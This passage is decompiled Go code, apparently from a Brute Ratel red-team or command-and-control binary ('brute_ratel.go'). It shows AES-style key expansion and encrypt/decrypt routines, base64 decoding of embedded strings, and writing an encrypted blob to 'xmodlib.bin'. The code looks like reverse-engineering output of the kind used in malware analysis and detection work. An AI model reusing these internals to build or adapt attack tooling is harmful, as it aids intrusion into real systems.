  unsigned __int64 v27; // [rsp+70h] [rbp-F8h]
  unsigned __int64 v28; // [rsp+78h] [rbp-F0h]
  _BYTE v29[176]; // [rsp+80h] [rbp-E8h] BYREF
  __int64 v30; // [rsp+130h] [rbp-38h]
  __int128 v31; // [rsp+138h] [rbp-30h]
  __int64 v32; // [rsp+148h] [rbp-20h]
  __int128 v33; // [rsp+150h] [rbp-18h]
  __int64 v34; // [rsp+170h] [rbp+8h]
  __int64 v35; // [rsp+170h] [rbp+8h]
  __int64 v36; // [rsp+178h] [rbp+10h]
  unsigned __int64 v37; // [rsp+178h] [rbp+10h]
  __int64 v38; // [rsp+180h] [rbp+18h]
  __int64 v39; // [rsp+180h] [rbp+18h]
  unsigned __int64 v40; // [rsp+188h] [rbp+20h]
  __int64 v41; // [rsp+188h] [rbp+20h]
  _3__QWORDs result; // 0:rax.8,8:rbx.8,16:rcx.8

  while ( (unsigned __int64)&v29[16] <= *(_QWORD *)(v4 + 16) )
  {
    v35 = a1;
    v37 = a2;
    v39 = a3;
    v41 = a4;
    runtime.morestack_noctxt(a1);
    a1 = v35;
    a2 = v37;
    a3 = v39;
    a4 = v41;
  }
  v40 = a4;
  v38 = a3;
  v36 = a2;
  v34 = a1;
  v30 = 0;
  v31 = 0;
  v32 = 0;
  v33 = 0;
  v24 = a2;
  v25 = a4;
  if ( (a2 & 0xF) != 0 )
    v24 = 16 * ((a2 >> 4) + 1);
  v5 = runtime.makeslice(&RTYPE_uint8, v24, v24);
  *(_QWORD *)&v31 = v24;
  *((_QWORD *)&v31 + 1) = v24;
  v30 = v5;
  v7 = v34;
  v8 = v36;
  for ( i = 0; (__int64)v8 > (__int64)i; i = v10 )
  {
    if ( *(unsigned __int8 *)(v7 + i) >= 0x80u )
    {
      v27 = i;
      v6 = runtime.decoderune(v7, v8, i)._1;
      i = v27;
      v11 = v36 <= v27;
      v7 = v34;
      v8 = v36;
      v10 = v6;
    }
    else
    {
      v10 = i + 1;
      v11 = v8 <= i;
    }
    if ( v11 )
      runtime.panicIndex(i, v6, v8);
    if ( i >= (unsigned __int64)v31 )
      runtime.panicIndex(i, v6, v31);
    *(_BYTE *)(v30 + i) = *(_BYTE *)(v7 + i);
  }
  if ( (v25 & 0xF) != 0 )
    v25 = 16 * (v25 / 16 + 1);
  v12 = runtime.makeslice(&RTYPE_uint8, v25, v25);
  *(_QWORD *)&v33 = v25;
  *((_QWORD *)&v33 + 1) = v25;
  v32 = v12;
  v14 = v38;
  v15 = v40;
  for ( j = 0; (__int64)v15 > (__int64)j; j = v17 )
  {
    if ( *(unsigned __int8 *)(v14 + j) >= 0x80u )
    {
      v26 = j;
      v13 = runtime.decoderune(v14, v15, j)._1;
      j = v26;
      v18 = v40 <= v26;
      v14 = v38;
      v15 = v40;
      v17 = v13;
    }
    else
    {
      v17 = j + 1;
      v18 = v15 <= j;
    }
    if ( v18 )
      runtime.panicIndex(j, v13, v15);
    if ( j >= (unsigned __int64)v33 )
      runtime.panicIndex(j, v13, v33);
    *(_BYTE *)(v32 + j) = *(_BYTE *)(v14 + j);
  }
  memset(v29, 0, sizeof(v29));
  if ( (__int64)v33 < 16 || v36 < 16 )
    os.Exit(0);
  main.KeyExpansion(v32, v33, *((__int64 *)&v33 + 1), (__int64)v29, 0xB0u, 176);
  for ( k = 0; v24 > (__int64)k; k = v28 + 16 )
  {
    if ( k > (unsigned __int64)v31 )
      runtime.panicSliceB(k, v19);
    v28 = k;
    main.encryptmsg(
      (k & ((__int64)(k - *((_QWORD *)&v31 + 1)) >> 63)) + v30,
      v31 - k,
      *((_QWORD *)&v31 + 1) - k,
      v32,
      v33,
      *((__int64 *)&v33 + 1),
      (__int64)v29,
      0xB0u,
      176);
  }
  result._0 = v30;
  result._2 = *((_QWORD *)&v31 + 1);
  result._1 = v31;
  return result;
}


/* ---- main.main.func8  @ ./brute_ratel.go:1463  ---- */


/* ---- main.main.func2  @ ./brute_ratel.go:1491  ---- */
// main.main.func2
__int64 __golang main.main.func2(
        __int64 a1,
        __int64 a2,
        __int64 a3,
        _BYTE *a4,
        uint8 *a5,
        __int64 a6,
        unsigned __int64 a7,
        __int64 a8,
        __int64 a9,
        __int64 a10,
        __int64 a11)
{
  __int64 v11; // r14
  __int64 v12; // rdx
  __int64 v13; // rdx
  __int64 v14; // rax
  __int64 v15; // rbx
  __int64 v16; // rdx
  __int64 v17; // rdx
  __int64 v18; // rdx
  __int64 v19; // rax
  __int64 v20; // rbx
  __int64 v21; // rdx
  __int64 v22; // r8
  unsigned __int64 v23; // rcx
  uint8 *v24; // rsi
  __int64 v25; // rax
  __int64 v26; // rbx
  __int64 v27; // rcx
  __int64 v28; // rax
  __int64 result; // rax
  os.File *v30; // rax
  void *tab; // rbx
  void *data; // rcx
  signed __int64 len; // rax
  __int64 v34; // rbx
  __int64 v35; // [rsp+12h] [rbp-108h]
  unsigned __int64 v36; // [rsp+1Ah] [rbp-100h]
  char v37[8]; // [rsp+3Ah] [rbp-E0h] BYREF
  char v38; // [rsp+42h] [rbp-D8h] BYREF
  char v39[32]; // [rsp+5Ah] [rbp-C0h] BYREF
  char v40[32]; // [rsp+7Ah] [rbp-A0h] BYREF
  char v41[32]; // [rsp+9Ah] [rbp-80h] BYREF
  __int64 v42; // [rsp+BAh] [rbp-60h]
  `[]uint8` v43; // [rsp+C2h] [rbp-58h]
  __int64 v44; // [rsp+DAh] [rbp-40h]
  `*os.File` v45; // [rsp+E2h] [rbp-38h]
  _QWORD v46[2]; // [rsp+EAh] [rbp-30h] BYREF
  __int128 v47; // [rsp+FAh] [rbp-20h] BYREF
  _QWORD *v48; // [rsp+10Ah] [rbp-10h]
  __int64 v49; // [rsp+132h] [rbp+18h]
  __int64 v50; // [rsp+132h] [rbp+18h]
  __int64 v51; // [rsp+13Ah] [rbp+20h]
  __int64 v52; // [rsp+13Ah] [rbp+20h]
  __int64 v53; // [rsp+142h] [rbp+28h]
  __int64 v54; // [rsp+142h] [rbp+28h]
  _BYTE *v55; // [rsp+14Ah] [rbp+30h]
  _BYTE *v56; // [rsp+14Ah] [rbp+30h]
  uint8 *v57; // [rsp+152h] [rbp+38h]
  uint8 *v58; // [rsp+152h] [rbp+38h]
  __int64 v59; // [rsp+15Ah] [rbp+40h]
  __int64 v60; // [rsp+15Ah] [rbp+40h]
  unsigned __int64 v61; // [rsp+162h] [rbp+48h]
  unsigned __int64 v62; // [rsp+162h] [rbp+48h]
  __int64 v63; // [rsp+16Ah] [rbp+50h]
  __int64 v64; // [rsp+172h] [rbp+58h]
  _2__QWORDs v65; // 0:kr60_16.16
  _2__QWORDs v66; // 0:krC0_16.16
  _2__QWORDs v67; // 0:krD0_16.16
  _2__QWORDs v68; // 0:krE0_16.16
  _2__QWORDs v69; // 0:krF0_16.16
  _2__QWORDs v70; // 0:kr100_16.16
  _2__QWORDs v71; // 0:kr110_16.16
  error v72; // 0:kr128_16.16
  _2__QWORDs v73; // 0:kr1A0_16.16
  _3__QWORDs v74; // 0:kr00_24.24
  _3__QWORDs v75; // 0:kr40_24.24
  _3__QWORDs v76; // 0:krA0_24.24
  _3__QWORDs v77; // 0:kr148_24.24
  _3__QWORDs v78; // 0:kr160_24.24
  _3__QWORDs v79; // 0:kr188_24.24
  _4__QWORDs v80; // 0:kr20_32.32
  _4__QWORDs v81; // 0:kr80_32.32
  `[]uint8` v82; // 0:rbx.8,8:rcx.8,16:rdi.8

  while ( (unsigned __int64)&v38 <= *(_QWORD *)(v11 + 16) )
  {
    v50 = a1;
    v52 = a2;
    v54 = a3;
    v56 = a4;
    v58 = a5;
    v60 = a6;
    v62 = a7;
    v63 = a8;
    v64 = a9;
    runtime.morestack_noctxt(a1);
    a1 = v50;
    a2 = v52;
    a3 = v54;
    a4 = v56;
    a5 = v58;
    a6 = v60;
    a7 = v62;
    a8 = v63;
    a9 = v64;
  }
  v48 = nullptr;
  v55 = a4;
  v49 = a1;
  v51 = a2;
  v61 = a7;
  v53 = a3;
  v59 = a6;
  v57 = a5;
  v74 = strings.genSplit(a8, a9, &unk_90F130, 1, 0, -1);
  if ( v74._1 == 0 )
    runtime.panicIndex(0, 0, 0);
  v42 = v74._0;
  strings.Replace(1, &unk_90F0B8, *(_QWORD *)v74._0, L"+", 1, -1);
  strings.Replace(1, L"/", v12, &unk_90EFD8, 1, -1);
  v14 = strings.Replace(1, L"+", v13, &unk_90F028, 1, -1);
  v80 = `encoding/base64.(*Encoding).DecodeString`(qword_B59300, v14, v15);
  result = v80._0;
  if ( v80._3 == 0 )
  {
    v77 = main.main.func2.1(v80._0, v80._1, v80._2, a10, a11);
    v75 = bytes.Trim(v77._0, v77._1, v77._2, &unk_910A88, 1);
    v65 = runtime.slicebytetostring(v41, v75._0, v75._1);
    v44 = v65._0;
    strings.Join(v42 + (((1LL - v74._2) >> 63) & 0x10), v74._1 - 1LL, v74._2 - 1LL, &unk_90F130, 1);
    strings.Replace(1, &unk_90F0B8, v16, L"+", 1, -1);
    strings.Replace(1, L"/", v17, &unk_90EFD8, 1, -1);
    v19 = strings.Replace(1, L"+", v18, &unk_90F028, 1, -1);
    v81 = `encoding/base64.(*Encoding).DecodeString`(qword_B59300, v19, v20);
    result = v81._0;
    if ( v81._3 == 0 )
    {
      v78 = main.main.func2.2(v81._0, v81._1, v81._2, a10, a11);
      v76 = bytes.Trim(v78._0, v78._1, v78._2, &unk_910A88, 1);
      v66 = runtime.slicebytetostring(v40, v76._0, v76._1);
      v67 = runtime.concatstring3(v39, v44, v65._1, &unk_90EFD8, 1, v66._0, v66._1);
      v43.cap = v67._0;
      v68 = runtime.slicebytetostring(v37, off_B4FA90, qword_B4FA98);
      v71 = main.main.func2.3(v43.cap, v67._1, v68._0, v68._1);
      len = v71._0;
      v34 = v71._1;
      v21 = v59;
      v22 = v59 + v71._1;
      v23 = v61;
      if ( v61 < v59 + v71._1 )
      {
        v43.len = v71._0;
        v25 = runtime.growslice(v71._1, &RTYPE_uint8);
        v21 = v59;
        v24 = (uint8 *)v25;
        v22 = v26;
        len = v43.len;
        v34 = v71._1;
      }
      else
      {
        v24 = v57;
      }
      v43.array = v24;
      v36 = v23;
      v35 = v22;
      runtime.memmove(&v24[v21], len, v34);
      v79 = main.main.func2.4(v43.array, v35, v36, v49, v51, v53);
      v43.array = (uint8 *)v79._0;
      v69 = os.OpenFile("xmodlib.bin", 11, 66, 384);
      v30 = (os.File *)v69._0;
      if ( v69._1 != 0 )
      {
        v45 = (`*os.File`)v69._0;
        v73 = ((_2__QWORDs (__golang *)(__int64))*(_QWORD *)(v69._1 + 24LL))(v27);
        v47 = 0;
        v28 = runtime.convTstring(v73._0, v73._1);
        *(_QWORD *)&v47 = &RTYPE_string;
        *((_QWORD *)&v47 + 1) = v28;
        v70 = fmt.Sprintf("Error: %s\n", 10, &v47, 1, 1);
        main.verbosity_logger(v70._0, v70._1);
        os.Exit(0);
        v30 = v45;
      }
      v46[0] = main.main.func2.5;
      v46[1] = v30;
      v48 = v46;
      v82.array = v43.array;
      v82.len = v79._1;
      v82.cap = v79._2;
      v72 = `os.(*File).Write`(v30, v82)._1;
      tab = v72.tab;
      data = v72.data;
      if ( v72.tab != nullptr )
        os.Exit(0);
      *v55 = 1;
      return ((__int64 (__golang *)(_QWORD, void *, void *))*v48)(*v48, tab, data);
    }
  }
  return result;
}


/* ---- main.main.func2.1  @ ./brute_ratel.go:1504  ---- */
// main.main.func2.1
_3__QWORDs __golang main.main.func2.1(__int64 a1, unsigned __int64 a2, __int64 a3, __int64 a4, unsigned __int64 a5)
{
  __int64 v5; // r14
  __int64 v6; // rax
  unsigned __int64 v7; // rbx
  __int64 v8; // rdx
  unsigned __int64 v9; // rsi
  unsigned __int64 i; // rax
  unsigned __int64 v11; // r9
  bool v12; // cc
  unsigned __int64 v13; // rbx
  __int64 v14; // rdx
  __int64 v15; // r9
  unsigned __int64 v16; // r10
  unsigned __int64 v17; // rax
  __int64 v21; // [rsp+58h] [rbp-E8h]
  unsigned __int64 v22; // [rsp+60h] [rbp-E0h]
  unsigned __int64 v23; // [rsp+68h] [rbp-D8h]
  _BYTE v24[176]; // [rsp+70h] [rbp-D0h] BYREF
  __int64 v25; // [rsp+120h] [rbp-20h]
  __int128 v26; // [rsp+128h] [rbp-18h]
  __int64 v27; // [rsp+148h] [rbp+8h]
  __int64 v28; // [rsp+148h] [rbp+8h]
  unsigned __int64 v29; // [rsp+150h] [rbp+10h]
  unsigned __int64 v30; // [rsp+150h] [rbp+10h]
  __int64 v31; // [rsp+158h] [rbp+18h]
  __int64 v32; // [rsp+158h] [rbp+18h]
  __int64 v33; // [rsp+160h] [rbp+20h]
  __int64 v34; // [rsp+160h] [rbp+20h]
  unsigned __int64 v35; // [rsp+168h] [rbp+28h]
  unsigned __int64 v36; // [rsp+168h] [rbp+28h]
  _3__QWORDs result; // 0:rax.8,8:rbx.8,16:rcx.8

  while ( (unsigned __int64)&v24[32] <= *(_QWORD *)(v5 + 16) )
  {
    v28 = a1;
    v30 = a2;
    v32 = a3;
    v34 = a4;
    v36 = a5;
    runtime.morestack_noctxt(a1);
    a1 = v28;
    a2 = v30;
    a3 = v32;
    a4 = v34;
    a5 = v36;
  }
  v29 = a2;
  v27 = a1;
  v33 = a4;
  v35 = a5;
  v31 = a3;
  v25 = 0;
  v26 = 0;
  v21 = a5;
  if ( (a5 & 0xF) != 0 )
    v21 = 16 * ((a5 >> 4) + 1);
  v6 = runtime.makeslice(&RTYPE_uint8, v21, v21);
  *(_QWORD *)&v26 = v21;
  *((_QWORD *)&v26 + 1) = v21;
  v25 = v6;
  v8 = v33;
  v9 = v35;
  for ( i = 0; (__int64)v9 > (__int64)i; i = v11 )
  {
    if ( *(unsigned __int8 *)(v8 + i) >= 0x80u )
    {
      v22 = i;
      v7 = runtime.decoderune(v8, v9, i)._1;
      i = v22;
      v12 = v35 <= v22;
      v8 = v33;
      v9 = v35;
      v11 = v7;
    }
    else
    {
      v11 = i + 1;
      v12 = v9 <= i;
    }
    if ( v12 )
      runtime.panicIndex(i, v7, v9);
    if ( i >= (unsigned __int64)v26 )
      runtime.panicIndex(i, v7, v26);
    *(_BYTE *)(v25 + i) = *(_BYTE *)(v8 + i);
  }
  memset(v24, 0, sizeof(v24));
  main.KeyExpansion(v25, v26, *((__int64 *)&v26 + 1), (__int64)v24, 0xB0u, 176);
  v14 = v31;
  v15 = v27;
  v16 = v29;
  v17 = 0;
  while ( (__int64)v16 > (__int64)v17 )
  {
    if ( v16 < v17 )
      runtime.panicSliceB(v17, v13);
    v23 = v17;
    main.decryptmsg(
      v15 + (v17 & ((__int64)(v17 - v14) >> 63)),
      v16 - v17,
      v14 - v17,
      v25,
      v26,
      *((__int64 *)&v26 + 1),
      (__int64)v24,
      0xB0u,
      176);
    v17 = v23 + 16;
    v13 = v29;
    v14 = v31;
    v15 = v27;
    v16 = v29;
  }
  result._0 = v15;
  result._1 = v16;
  result._2 = v14;
  return result;
}


/* ---- main.main.func2.2  @ ./brute_ratel.go:1533  ---- */
// main.main.func2.2
_3__QWORDs __golang main.main.func2.2(__int64 a1, unsigned __int64 a2, __int64 a3, __int64 a4, unsigned __int64 a5)
{
  __int64 v5; // r14
  __int64 v6; // rax
  unsigned __int64 v7; // rbx
  __int64 v8; // rdx
  unsigned __int64 v9; // rsi
  unsigned __int64 i; // rax
  unsigned __int64 v11; // r9
  bool v12; // cc
  unsigned __int64 v13; // rbx
  __int64 v14; // rdx
  __int64 v15; // r9
  unsigned __int64 v16; // r10
  unsigned __int64 v17; // rax
  __int64 v21; // [rsp+58h] [rbp-E8h]
  unsigned __int64 v22; // [rsp+60h] [rbp-E0h]
  unsigned __int64 v23; // [rsp+68h] [rbp-D8h]
  _BYTE v24[176]; // [rsp+70h] [rbp-D0h] BYREF
  __int64 v25; // [rsp+120h] [rbp-20h]
  __int128 v26; // [rsp+128h] [rbp-18h]
  __int64 v27; // [rsp+148h] [rbp+8h]
  __int64 v28; // [rsp+148h] [rbp+8h]
  unsigned __int64 v29; // [rsp+150h] [rbp+10h]
  unsigned __int64 v30; // [rsp+150h] [rbp+10h]
  __int64 v31; // [rsp+158h] [rbp+18h]
  __int64 v32; // [rsp+158h] [rbp+18h]
  __int64 v33; // [rsp+160h] [rbp+20h]
  __int64 v34; // [rsp+160h] [rbp+20h]
  unsigned __int64 v35; // [rsp+168h] [rbp+28h]
  unsigned __int64 v36; // [rsp+168h] [rbp+28h]
  _3__QWORDs result; // 0:rax.8,8:rbx.8,16:rcx.8

  while ( (unsigned __int64)&v24[32] <= *(_QWORD *)(v5 + 16) )
  {
    v28 = a1;
    v30 = a2;
    v32 = a3;
    v34 = a4;
    v36 = a5;
    runtime.morestack_noctxt(a1);
    a1 = v28;
    a2 = v30;
    a3 = v32;
    a4 = v34;
    a5 = v36;
  }
  v29 = a2;
  v27 = a1;
  v33 = a4;
  v35 = a5;
  v31 = a3;
  v25 = 0;
  v26 = 0;
  v21 = a5;
  if ( (a5 & 0xF) != 0 )
    v21 = 16 * ((a5 >> 4) + 1);
  v6 = runtime.makeslice(&RTYPE_uint8, v21, v21);
  *(_QWORD *)&v26 = v21;
  *((_QWORD *)&v26 + 1) = v21;
  v25 = v6;
  v8 = v33;
  v9 = v35;
  for ( i = 0; (__int64)v9 > (__int64)i; i = v11 )
  {
    if ( *(unsigned __int8 *)(v8 + i) >= 0x80u )
    {
      v22 = i;
      v7 = runtime.decoderune(v8, v9, i)._1;
      i = v22;
      v12 = v35 <= v22;
      v8 = v33;
      v9 = v35;
      v11 = v7;
    }
    else
    {
      v11 = i + 1;
      v12 = v9 <= i;
    }
    if ( v12 )
      runtime.panicIndex(i, v7, v9);
    if ( i >= (unsigned __int64)v26 )
      runtime.panicIndex(i, v7, v26);
    *(_BYTE *)(v25 + i) = *(_BYTE *)(v8 + i);
  }
  memset(v24, 0, sizeof(v24));
  main.KeyExpansion(v25, v26, *((__int64 *)&v26 + 1), (__int64)v24, 0xB0u, 176);
  v14 = v31;
  v15 = v27;
  v16 = v29;
  v17 = 0;
  while ( (__int64)v16 > (__int64)v17 )
  {
    if ( v16 < v17 )
      runtime.panicSliceB(v17, v13);
    v23 = v17;
    main.decryptmsg(
      v15 + (v17 & ((__int64)(v17 - v14) >> 63)),
      v16 - v17,
      v14 - v17,
      v25,
      v26,
      *((__int64 *)&v26 + 1),
      (__int64)v24,
      0xB0u,
      176);
    v17 = v23 + 16;
    v13 = v29;
    v14 = v31;
    v15 = v27;
    v16 = v29;
  }
  result._0 = v15;
  result._1 = v16;
  result._2 = v14;
  return result;
}


/* ---- main.main.func2.3  @ ./brute_ratel.go:1554  ---- */
// main.main.func2.3
_3__QWORDs __golang main.main.func2.3(__int64 a1, unsigned __int64 a2, __int64 a3, __int64 a4)
{
  __int64 v4; // r14
  __int64 v5; // rax
  unsigned __int64 v6; // rbx
  __int64 v7; // rdx
  unsigned __int64 v8; // rsi
  unsigned __int64 i; // rax
  unsigned __int64 v10; // rdi
  bool v11; // cc
  __int64 v12; // rax
  unsigned __int64 v13; // rbx
  __int64 v14; // rdx
  unsigned __int64 v15; // rsi
  unsigned __int64 j; // rax
  unsigned __int64 v17; // r9
  bool v18; // cc
  __int64 v19; // rbx
  unsigned __int64 k; // rax
  __int64 v24; // [rsp+58h] [rbp-110h]
  __int64 v25; // [rsp+60h] [rbp-108h]
  unsigned __int64 v26; // [rsp+68h] [rbp-100h]
  unsigned __int64 v27; // [rsp+70h] [rbp-F8h]
  unsigned __int64 v28; // [rsp+78h] [rbp-F0h]
  _BYTE v29[176]; // [rsp+80h] [rbp-E8h] BYREF
  __int64 v30; // [rsp+130h] [rbp-38h]
  __int128 v31; // [rsp+138h] [rbp-30h]
  __int64 v32; // [rsp+148h] [rbp-20h]
  __int128 v33; // [rsp+150h] [rbp-18h]
  __int64 v34; // [rsp+170h] [rbp+8h]
  __int64 v35; // [rsp+170h] [rbp+8h]
  unsigned __int64 v36; // [rsp+178h] [rbp+10h]
  unsigned __int64 v37; // [rsp+178h] [rbp+10h]
  __int64 v38; // [rsp+180h] [rbp+18h]
  __int64 v39; // [rsp+180h] [rbp+18h]
  unsigned __int64 v40; // [rsp+188h] [rbp+20h]
  __int64 v41; // [rsp+188h] [rbp+20h]
  _3__QWORDs result; // 0:rax.8,8:rbx.8,16:rcx.8

  while ( (unsigned __int64)&v29[16] <= *(_QWORD *)(v4 + 16) )
  {
    v35 = a1;
    v37 = a2;
    v39 = a3;
    v41 = a4;
    runtime.morestack_noctxt(a1);
    a1 = v35;
    a2 = v37;
    a3 = v39;
    a4 = v41;
  }
  v40 = a4;
  v38 = a3;
  v36 = a2;
  v34 = a1;
  v30 = 0;
  v31 = 0;
  v32 = 0;
  v33 = 0;
  v24 = a2;
  v25 = a4;
  if ( (a2 & 0xF) != 0 )
    v24 = 16 * ((a2 >> 4) + 1);
  v5 = runtime.makeslice(&RTYPE_uint8, v24, v24);
  *(_QWORD *)&v31 = v24;
  *((_QWORD *)&v31 + 1) = v24;
  v30 = v5;
  v7 = v34;
  v8 = v36;
  for ( i = 0; (__int64)v8 > (__int64)i; i = v10 )
  {
    if ( *(unsigned __int8 *)(v7 + i) >= 0x80u )
    {
      v27 = i;
      v6 = runtime.decoderune(v7, v8, i)._1;
      i = v27;
      v11 = v36 <= v27;
      v7 = v34;
      v8 = v36;
      v10 = v6;
    }
    else
    {
      v10 = i + 1;
      v11 = v8 <= i;
    }
    if ( v11 )
      runtime.panicIndex(i, v6, v8);
    if ( i >= (unsigned __int64)v31 )
      runtime.panicIndex(i, v6, v31);
    *(_BYTE *)(v30 + i) = *(_BYTE *)(v7 + i);
  }
  if ( (v25 & 0xF) != 0 )
    v25 = 16 * (v25 / 16 + 1);
  v12 = runtime.makeslice(&RTYPE_uint8, v25, v25);
  *(_QWORD *)&v33 = v25;
  *((_QWORD *)&v33 + 1) = v25;
  v32 = v12;
  v14 = v38;
  v15 = v40;
  for ( j = 0; (__int64)v15 > (__int64)j; j = v17 )
  {
    if ( *(unsigned __int8 *)(v14 + j) >= 0x80u )
    {
      v26 = j;
      v13 = runtime.decoderune(v14, v15, j)._1;
      j = v26;
      v18 = v40 <= v26;
      v14 = v38;
      v15 = v40;
      v17 = v13;
    }
    else
    {
      v17 = j + 1;
      v18 = v15 <= j;
    }
    if ( v18 )
      runtime.panicIndex(j, v13, v15);
    if ( j >= (unsigned __int64)v33 )
      runtime.panicIndex(j, v13, v33);
    *(_BYTE *)(v32 + j) = *(_BYTE *)(v14 + j);
  }
  memset(v29, 0, sizeof(v29));
  main.KeyExpansion(v32, v33, *((__int64 *)&v33 + 1), (__int64)v29, 0xB0u, 176);
  for ( k = 0; v24 > (__int64)k; k = v28 + 16 )
  {
    if ( k > (unsigned __int64)v31 )
      runtime.panicSliceB(k, v19);
    v28 = k;
    main.EncryptVortexMsg(
      (k & ((__int64)(k - *((_QWORD *)&v31 + 1)) >> 63)) + v30,
      v31 - k,
      *((_QWORD *)&v31 + 1) - k,
      v32,
      v33,
      *((__int64 *)&v33 + 1),
      (__int64)v29,
      0xB0u,
      176);
  }
  result._0 = v30;
  result._2 = *((_QWORD *)&v31 + 1);
  result._1 = v31;
  return result;
}


/* ---- main.main.func2.4  @ ./brute_ratel.go:1582  ---- */
// main.main.func2.4
_3__QWORDs __golang main.main.func2.4(
        __int64 a1,
        unsigned __int64 a2,
        __int64 a3,
        __int64 a4,
        unsigned __int64 a5,
        __int64 a6)
{
  __int64 v6; // r14
  __int64 v7; // rax
  __int64 v8; // rcx
  __int64 v9; // rcx
  __int64 v10; // rax
  unsigned __int64 v11; // rbx
  unsigned __int64 v12; // rdx
  __int64 v16; // [rsp+58h] [rbp-E0h]
  unsigned __int64 v17; // [rsp+60h] [rbp-D8h]
  _BYTE v18[176]; // [rsp+68h] [rbp-D0h] BYREF
  __int64 v19; // [rsp+118h] [rbp-20h]
  __int128 v20; // [rsp+120h] [rbp-18h]
  __int64 v21; // [rsp+140h] [rbp+8h]
  __int64 v22; // [rsp+140h] [rbp+8h]
  __int64 v23; // [rsp+148h] [rbp+10h]
  unsigned __int64 v24; // [rsp+148h] [rbp+10h]
  __int64 v25; // [rsp+150h] [rbp+18h]
  __int64 v26; // [rsp+158h] [rbp+20h]
  __int64 v27; // [rsp+158h] [rbp+20h]
  unsigned __int64 v28; // [rsp+160h] [rbp+28h]
  unsigned __int64 v29; // [rsp+160h] [rbp+28h]
  __int64 v30; // [rsp+168h] [rbp+30h]
  __int64 v31; // [rsp+168h] [rbp+30h]
  _3__QWORDs result; // 0:rax.8,8:rbx.8,16:rcx.8

  while ( (unsigned __int64)&v18[40] <= *(_QWORD *)(v6 + 16) )
  {
    v22 = a1;
    v24 = a2;
    v25 = a3;
    v27 = a4;
    v29 = a5;
    v31 = a6;
    runtime.morestack_noctxt(a1);
    a1 = v22;
    a2 = v24;
    a3 = v25;
    a4 = v27;
    a5 = v29;
    a6 = v31;
  }
  v23 = a2;
  v30 = a6;
  v28 = a5;
  v26 = a4;
  v21 = a1;
  v19 = 0;
  v20 = 0;
  v16 = a2;
  if ( (a2 & 0xF) != 0 )
    v16 = 16 * ((a2 >> 4) + 1);
  v7 = runtime.makeslice(&RTYPE_uint8, v16, v16);
  v8 = v16;
  *(_QWORD *)&v20 = v16;
  *((_QWORD *)&v20 + 1) = v16;
  v19 = v7;
  if ( v23 < v16 )
    v8 = v23;
  if ( v7 != v21 )
    runtime.memmove(v7, v21, v8);
  memset(v18, 0, sizeof(v18));
  main.KeyExpansion(v26, v28, v30, (__int64)v18, 0xB0u, 176);
  v9 = v30;
  v10 = v26;
  v11 = v28;
  v12 = 0;
  while ( v16 > (__int64)v12 )
  {
    if ( v12 > (unsigned __int64)v20 )
      runtime.panicSliceB(v12, v11);
    v17 = v12;
    main.EncryptVortexMsg(
      (v12 & ((__int64)(v12 - *((_QWORD *)&v20 + 1)) >> 63)) + v19,
      v20 - v12,
      *((_QWORD *)&v20 + 1) - v12,
      v10,
      v11,
      v9,
      (__int64)v18,
      0xB0u,
      176);
    v12 = v17 + 16;
    v10 = v26;
    v9 = v30;
    v11 = v28;
  }
  result._0 = v19;
  result._2 = *((_QWORD *)&v20 + 1);
  result._1 = v20;
  return result;
}


/* ---- main.main.func2.5  @ ./brute_ratel.go:1602  ---- */


/* ---- main.main.func3  @ ./brute_ratel.go:1632  ---- */
// main.main.func3
_3__QWORDs __golang main.main.func3(
        __int64 a1,
        unsigned __int64 a2,
        __int64 a3,
        __int64 a4,
        unsigned __int64 a5,
        __int64 a6)
{
  __int64 v6; // r14
  __int64 v7; // rax
  __int64 v8; // rdx
  __int64 v9; // r9
  unsigned __int64 v10; // r10
  unsigned __int64 v11; // rbx
  unsigned __int64 v12; // rsi
  _BYTE v16[184]; // [rsp+60h] [rbp-B8h] BYREF
  __int64 v17; // [rsp+120h] [rbp+8h]
  __int64 v18; // [rsp+120h] [rbp+8h]
  unsigned __int64 v19; // [rsp+128h] [rbp+10h]
  unsigned __int64 v20; // [rsp+128h] [rbp+10h]
  __int64 v21; // [rsp+130h] [rbp+18h]
  __int64 v22; // [rsp+130h] [rbp+18h]
  __int64 v23; // [rsp+138h] [rbp+20h]
  unsigned __int64 v24; // [rsp+140h] [rbp+28h]
  unsigned __int64 v25; // [rsp+140h] [rbp+28h]
  __int64 v26; // [rsp+148h] [rbp+30h]
  _3__QWORDs result; // 0:rax.8,8:rbx.8,16:rcx.8

  while ( (unsigned __int64)&v16[48] <= *(_QWORD *)(v6 + 16) )
  {
    v18 = a1;
    v20 = a2;
    v22 = a3;
    v23 = a4;
    v25 = a5;
    v26 = a6;
    runtime.morestack_noctxt(a1);
    a1 = v18;
    a2 = v20;
    a3 = v22;
    a4 = v23;
    a5 = v25;
    a6 = v26;
  }
  if ( (a2 & 0xF) != 0 )
  {
    result._0 = 0;
    result._1 = 0;
    result._2 = 0;
  }
  else
  {
    v19 = a2;
    v17 = a1;
    v24 = a5;
    v21 = a3;
    v7 = a4;
    memset(v16, 0, 176);
    main.KeyExpansion(v7, a5, a6, (__int64)v16, 0xB0u, 176);
    v8 = v21;
    v9 = v17;
    v10 = v19;
    v11 = v24;
    v12 = 0;
    while ( (__int64)v10 > (__int64)v12 )
    {
      if ( v10 < v12 )
        runtime.panicSliceB(v12, v11);
      v12 += 16LL;
      v8 = v21;
      v11 = v24;
      v9 = v17;
      v10 = v19;
    }
    result._0 = v9;
    result._1 = v10;
    result._2 = v8;
  }
  return result;
}


/* ---- main.main.func4  @ ./brute_ratel.go:1664  ---- */
// main.main.func4
_3__QWORDs __golang main.main.func4(__int64 a1, unsigned __int64 a2, __int64 a3, __int64 a4, unsigned __int64 a5)
{
  __int64 v5; // r14
  __int64 v6; // rax
  unsigned __int64 v7; // rbx
  __int64 v8; // rdx
  unsigned __int64 v9; // rsi
  unsigned __int64 i; // rax
  unsigned __int64 v14; // r9
  bool v15; // cc
  unsigned __int64 v16; // rbx
  __int64 v17; // rdx
  __int64 v18; // r9
  unsigned __int64 v19; // r10
  unsigned __int64 v20; // rax
  __int64 v21; // [rsp+58h] [rbp-E8h]
  unsigned __int64 v22; // [rsp+60h] [rbp-E0h]
  _BYTE v23[176]; // [rsp+70h] [rbp-D0h] BYREF
  __int64 v24; // [rsp+120h] [rbp-20h]
  __int128 v25; // [rsp+128h] [rbp-18h]
  __int64 v26; // [rsp+148h] [rbp+8h]
  __int64 v27; // [rsp+148h] [rbp+8h]
  unsigned __int64 v28; // [rsp+150h] [rbp+10h]
  unsigned __int64 v29; // [rsp+150h] [rbp+10h]
  __int64 v30; // [rsp+158h] [rbp+18h]
  __int64 v31; // [rsp+158h] [rbp+18h]
  __int64 v32; // [rsp+160h] [rbp+20h]
